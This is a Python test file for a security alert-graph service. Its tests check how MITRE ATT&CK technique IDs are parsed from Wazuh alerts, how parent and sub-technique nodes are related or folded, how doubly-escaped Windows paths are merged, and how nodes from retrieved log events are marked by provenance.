# 9,188 alert bodies carry the technique list as a serialised Java map,
# `{0=T1055.001, 1=T1106}`. `_ID_SEPARATORS` had no `,`, `{`, `}` or `=`, so
# `_technique_ids` matched none of it; the clean nodes came from elsewhere and
# `rule.mitre.id` reached a node id unvalidated, which drew two nodes labelled
# `{0=T1489}` and `{0=T1098}` and lost the technique inside each.

from app.services.alert_graph_extraction_service import _technique_ids


def test_a_serialised_map_yields_every_id_in_it():
    assert _technique_ids("{0=T1055.001, 1=T1106}") == ["T1055.001", "T1106"]
    assert _technique_ids("{0=T1098, 1=T1136, 2=T1531}") == [
        "T1098", "T1136", "T1531",
    ]


def test_a_single_entry_map_is_not_mistaken_for_an_id():
    """The exact two values that reached the graph verbatim."""
    assert _technique_ids("{0=T1489}") == ["T1489"]
    assert _technique_ids("{0=T1098}") == ["T1098"]


def test_the_separators_already_relied_on_still_work():
    assert _technique_ids("T1082/T1046") == ["T1082", "T1046"]
    assert _technique_ids("T1059 T1105") == ["T1059", "T1105"]
    assert _technique_ids("T1059;T1105|T1106") == ["T1059", "T1105", "T1106"]


def test_a_comma_separated_list_is_split():
    assert _technique_ids("T1059, T1105") == ["T1059", "T1105"]


def test_the_map_index_is_not_read_as_a_technique():
    """`0=` and `1=` are positions, not ids, and must not survive the split."""
    assert "0" not in _technique_ids("{0=T1055.001, 1=T1106}")
    assert all(t.startswith("T") for t in _technique_ids("{0=T1055.001, 1=T1106}"))


def test_malformed_remains_rejected_rather_than_guessed():
    assert _technique_ids("{0=T149}") == []
    assert _technique_ids("TA0002") == []
    assert _technique_ids("not a technique") == []
    assert _technique_ids("") == []


def test_case_is_normalised_on_input():
    assert _technique_ids("t1098") == ["T1098"]
    assert _technique_ids("{0=t1059.001}") == ["T1059.001"]


def test_duplicates_collapse_and_order_is_kept():
    assert _technique_ids("{0=T1106, 1=T1055.001, 2=T1106}") == [
        "T1106", "T1055.001",
    ]


# --- a claim at two depths is a refinement, not a contradiction ------------
#
# Rules skew to parents and the assessment emits both, so T1071 from the rule
# beside T1071.001 from the telemetry draws two nodes with opposing
# provenance, which reads as disagreement. They agree. 202 runs are in this
# state, and the CLI already excludes them from the conflicts sent to
# detection owners — the graph did not.

def _extracted(rule_ids, model_only):
    import json
    body = json.dumps({
        "rule": {"mitre": {"id": rule_ids}, "id": "1", "description": "x"},
        "agent": {"name": "h1"},
    })
    return extract(body, risk_score=10, confirmed_techniques=[],
                   model_only_techniques=model_only)


def _refines(ex):
    return {(e.source, e.target) for e in ex.edges if e.kind == "refines"}


def test_a_sub_technique_refines_the_parent_drawn_beside_it():
    ex = _extracted(["T1071"], ["T1071.001"])
    assert _refines(ex) == {("technique:T1071.001", "technique:T1071")}


def test_the_relation_is_drawn_whichever_side_named_which():
    """The rule may hold the sub-technique and the telemetry the parent."""
    ex = _extracted(["T1059.001"], ["T1059"])
    assert _refines(ex) == {("technique:T1059.001", "technique:T1059")}


def test_no_edge_when_the_parent_is_not_on_this_alert():
    """The relation is between two nodes that are both already drawn and
    already evidenced. Inventing the parent would be a different claim."""
    ex = _extracted(["T1071.001"], [])
    assert _refines(ex) == set()
    assert not any(n.merge_key == "technique:T1071" for n in ex.entities)


def test_no_edge_between_unrelated_techniques():
    ex = _extracted(["T1071"], ["T1059"])
    assert _refines(ex) == set()


def test_no_edge_between_two_siblings():
    """T1071.001 and T1071.002 are both refinements of a parent that is not
    here; neither refines the other."""
    ex = _extracted(["T1071.001"], ["T1071.002"])
    assert _refines(ex) == set()


def test_the_warrant_is_stated_as_attacks_and_not_ours():
    ex = _extracted(["T1071"], ["T1071.001"])
    edge = next(e for e in ex.edges if e.kind == "refines")
    assert edge.attrs.get("warrant") == "attack_hierarchy"


def test_both_nodes_keep_their_own_provenance():
    """The edge explains the relation; it does not merge the two claims or
    relabel either side."""
    ex = _extracted(["T1071"], ["T1071.001"])
    by_key = {n.merge_key: n for n in ex.entities if n.kind == "technique"}
    assert by_key["technique:T1071"].attrs["named_by"] == "rule_only"
    assert by_key["technique:T1071.001"].attrs["named_by"] == "model_only"


# --- a parent folds into its child only when one source named both ---------

from app.services.alert_graph_assembly_service import AlertEvidence, assemble


def _assembled(rule_ids, model_only):
    ex = _extracted(rule_ids, model_only)
    return assemble([AlertEvidence(
        run_id="r1", rule_id="1", detection="x", event_time=None,
        source_severity=None, extracted=ex,
    )])


def _techniques(graph):
    return {
        n["attrs"].get("id"): n["attrs"]
        for n in graph["nodes"] if n["kind"] == "technique"
    }


def test_same_provenance_folds_the_parent_into_the_child():
    """2,603 rule_only/rule_only pairs and 180 model_only/model_only ones:
    one namer asserting the same thing at two depths, so the parent carries
    nothing the child does not."""
    t = _techniques(_assembled(["T1218", "T1218.011"], []))
    assert set(t) == {"T1218.011"}
    assert t["T1218.011"]["absorbed_parent"] == "T1218"


def test_different_provenance_keeps_both_nodes():
    """202 rule_only/model_only pairs. Folding would put one named_by on a
    node two different sources named at two different depths."""
    t = _techniques(_assembled(["T1071"], ["T1071.001"]))
    assert set(t) == {"T1071", "T1071.001"}
    assert "absorbed_parent" not in t["T1071.001"]


def test_the_refines_edge_survives_only_where_both_nodes_do():
    folded = _assembled(["T1218", "T1218.011"], [])
    kept = _assembled(["T1071"], ["T1071.001"])
    assert not [e for e in folded["edges"] if e["kind"] == "refines"]
    assert len([e for e in kept["edges"] if e["kind"] == "refines"]) == 1


def test_the_fold_is_recorded_not_silent():
    """The surviving node must be able to say what it absorbed. Without that
    an analyst sees two cases with different node counts and no account of
    why — an unexplained difference, which is worse than the duplicate."""
    graph = _assembled(["T1218", "T1218.011"], [])
    node = next(n for n in graph["nodes"] if n["kind"] == "technique")
    assert "technique:T1218" in node["absorbed"]
    assert node["attrs"]["absorbed_parent"] == "T1218"


def test_the_child_keeps_its_own_identity_after_absorbing():
    t = _techniques(_assembled(["T1218", "T1218.011"], []))
    assert t["T1218.011"]["id"] == "T1218.011"
    assert t["T1218.011"]["named_by"] == "rule_only"


def test_an_unrelated_technique_is_never_folded():
    t = _techniques(_assembled(["T1071", "T1059"], []))
    assert set(t) == {"T1071", "T1059"}


def test_a_lone_sub_technique_is_untouched():
    t = _techniques(_assembled(["T1218.011"], []))
    assert set(t) == {"T1218.011"}
    assert "absorbed_parent" not in t["T1218.011"]


# --- one file, two spellings of the same backslash --------------------------


def _raw_evidence(entities, edges=(), *, run_id="r1", rule="100210", at=NOW, level=12):
    """Evidence built from entity rows directly, which is how the stored
    graph reaches the assembler — `graph_for_runs` rebuilds exactly this."""
    from app.services.alert_graph_extraction_service import Edge, Entity, Extracted

    found = Extracted()
    found.entities.extend(
        Entity(kind=k, merge_key=mk, label=lb, basis=b, attrs=dict(a))
        for k, mk, lb, b, a in entities
    )
    found.edges.extend(
        Edge(kind=k, source=s, target=t, basis=b, attrs={}) for k, s, t, b in edges
    )
    return AlertEvidence(
        run_id=run_id, rule_id=rule, detection="d", event_time=at,
        source_severity=level, extracted=found,
    )


DOUBLED = r"file:exp-3xyzck3:c:\\users\\cciornei\\downloads\\action1_agent (1).msi"
SINGLE = r"file:exp-3xyzck3:c:\users\cciornei\downloads\action1_agent (1).msi"


def test_one_file_stored_two_ways_is_one_node():
    """**Measured on the live estate 2026-12-31.** Wazuh doubles backslashes
    in most Windows values but not all, and `norm_path` lowercases and flips
    slashes without unescaping — so 872 entities existed in both spellings
    across 1,631 of 28,588 runs, each drawn as two nodes with its edges split
    between them.
    """
    graph = assemble([
        _raw_evidence(
            [
                ("process", "process:guid:abc", "msiexec.exe", OBSERVED, {"host": "h"}),
                ("file", DOUBLED, "action1_agent (1).msi", OBSERVED, {"host": "h"}),
                ("file", SINGLE, "action1_agent (1).msi", OBSERVED, {"host": "h"}),
            ],
            [("wrote_file", "process:guid:abc", DOUBLED, OBSERVED),
             ("opened_file", "process:guid:abc", SINGLE, OBSERVED)],
        )
    ])
    files = [n for n in graph["nodes"] if n["kind"] == "file"]
    assert len(files) == 1, [n["id"] for n in files]
    # The unescaped spelling survives, so the id a reader sees is the path as
    # Windows wrote it.
    assert files[0]["id"] == SINGLE
    assert DOUBLED in files[0]["absorbed"]
    assert files[0]["attrs"]["merged_escaping"] is True
    assert graph["merged_escaping"] == 1
    # Both edges land on the surviving node rather than one each.
    assert {e["target"] for e in graph["edges"]} == {SINGLE}


def test_a_unc_path_is_not_unescaped_into_a_different_file():
    """**The safety property.** `\\\\server\\share` legitimately begins with two
    backslashes; unescaping it would invent a path. Nothing merges unless the
    unescaped spelling is itself present as a node, and for a real UNC path it
    never is. This is the fourteenth delimiter bug's shape, refused."""
    unc = r"file:h:\\fileserver\payroll\run.exe"
    graph = assemble([
        _raw_evidence([
            ("file", unc, "run.exe", OBSERVED, {"host": "h"}),
            ("file", r"file:h:c:\temp\other.exe", "other.exe", OBSERVED, {"host": "h"}),
        ])
    ])
    assert {n["id"] for n in graph["nodes"]} == {unc, r"file:h:c:\temp\other.exe"}
    assert graph["merged_escaping"] == 0


def test_a_graph_with_nothing_to_unescape_says_so():
    """The control: the counter is 0, not absent, so a reader can tell
    'nothing was folded' from 'the pass did not run'."""
    graph = assemble([
        _raw_evidence([("file", SINGLE, "action1_agent (1).msi", OBSERVED, {"host": "h"})])
    ])
    assert graph["merged_escaping"] == 0
    assert len([n for n in graph["nodes"] if n["kind"] == "file"]) == 1


# --- where a node came from: the alert, or what we went and fetched ----------


def _event(**fields: str) -> dict[str, object]:
    return {"fields": [{"name": k, "value": v} for k, v in fields.items()]}


def test_a_node_only_the_retrieved_events_named_says_so():
    """The alert is what fired; the retrieved events are what this platform
    went and fetched around it. They are not the same evidence, and a reader
    who cannot tell them apart reads our own search as the detection."""
    out = extract(
        "agent.name: EXP-3XYZCK3\ndata.win.eventdata.image: C:\\\\Windows\\\\brave.exe\n",
        log_events=[_event(**{
            "agent.name": "EXP-3XYZCK3",
            "data.win.eventdata.image": "C:\\\\Windows\\\\System32\\\\svchost.exe",
        })],
    )
    by_label = {e.label: e for e in out.entities}
    svchost = next(e for k, e in by_label.items() if "svchost" in k.lower())
    assert svchost.attrs.get("from_investigation") is True


def test_a_node_the_alert_named_keeps_the_alerts_provenance():
    """First seen, not only seen. A process in both the alert and its log
    context was named by the alert, and marking it as ours would hand the
    detection's own finding to our retrieval."""
    out = extract(
        "agent.name: EXP-3XYZCK3\ndata.win.eventdata.image: C:\\\\Windows\\\\brave.exe\n",
        log_events=[_event(**{
            "agent.name": "EXP-3XYZCK3",
            "data.win.eventdata.image": "C:\\\\Windows\\\\brave.exe",
        })],
    )
    brave = next(e for e in out.entities if "brave" in e.label.lower())
    assert "from_investigation" not in brave.attrs


def test_with_no_retrieved_events_nothing_is_attributed_to_the_investigation():
    """The control. Every node here came from the alert, so the caption must
    be absent rather than present-and-false."""
    out = extract(
        "agent.name: EXP-3XYZCK3\ndata.win.eventdata.image: C:\\\\Windows\\\\brave.exe\n"
    )
    assert out.entities
    assert all("from_investigation" not in e.attrs for e in out.entities)


# --- ATT&CK ids on the retrieved events --------------------------------------


def test_the_flat_rule_shape_the_collector_writes_is_read():
    """Two writers, two shapes, and the reader knew only one.

    `fields_of_log_event` read a nested `rule.mitre.id` — the shape OpenSearch
    returns — while the collector that writes these rows flattens the rule to
    `mitre_id`. The nested branch never matched a stored event, so every
    alert's graph drew exactly one technique however many events it read.
    """
    out = fields_of_log_event({"rule": {"id": "92052", "mitre_id": ["T1059.001"]}})
    assert out["rule.mitre.id"] == ["T1059.001"]


def test_the_nested_rule_shape_still_works():
    """The control: the shape that was already read must keep being read."""
    out = fields_of_log_event({"rule": {"mitre": {"id": ["T1105"]}}})
    assert out["rule.mitre.id"] == ["T1105"]


def test_a_rule_with_no_technique_claims_none():
    """Absence stays absence: a rule that names no technique must not acquire
    one from the alert it was retrieved beside."""
    assert "rule.mitre.id" not in fields_of_log_event({"rule": {"id": "5710"}})


def test_a_technique_named_only_by_a_retrieved_event_becomes_a_node():
    """The seam, end to end: the collector's shape through to a drawn node."""
    out = extract(
        "agent.name: EXP-3XYZCK3\n",
        log_events=[{
            "fields": [{"name": "agent.name", "value": "EXP-3XYZCK3"}],
            "rule": {"id": "92052", "mitre_id": ["T1059.001"]},
        }],
    )
    techniques = [e for e in out.entities if e.kind == "technique"]
    assert [t.label for t in techniques] == ["T1059.001"]
    # And it is the investigation's finding, not the alert's.
    assert techniques[0].attrs.get("from_investigation") is True


def test_a_malformed_id_on_a_retrieved_event_is_still_refused():
    """The validation chokepoint applies whichever field the id arrived in:
    two runs once drew a node labelled `{0=T1489}`."""
    out = extract(
        "agent.name: EXP-3XYZCK3\n",
        log_events=[{
            "fields": [{"name": "agent.name", "value": "EXP-3XYZCK3"}],
            "rule": {"id": "1", "mitre_id": ["not-a-technique"]},
        }],
    )
    assert [e for e in out.entities if e.kind == "technique"] == []
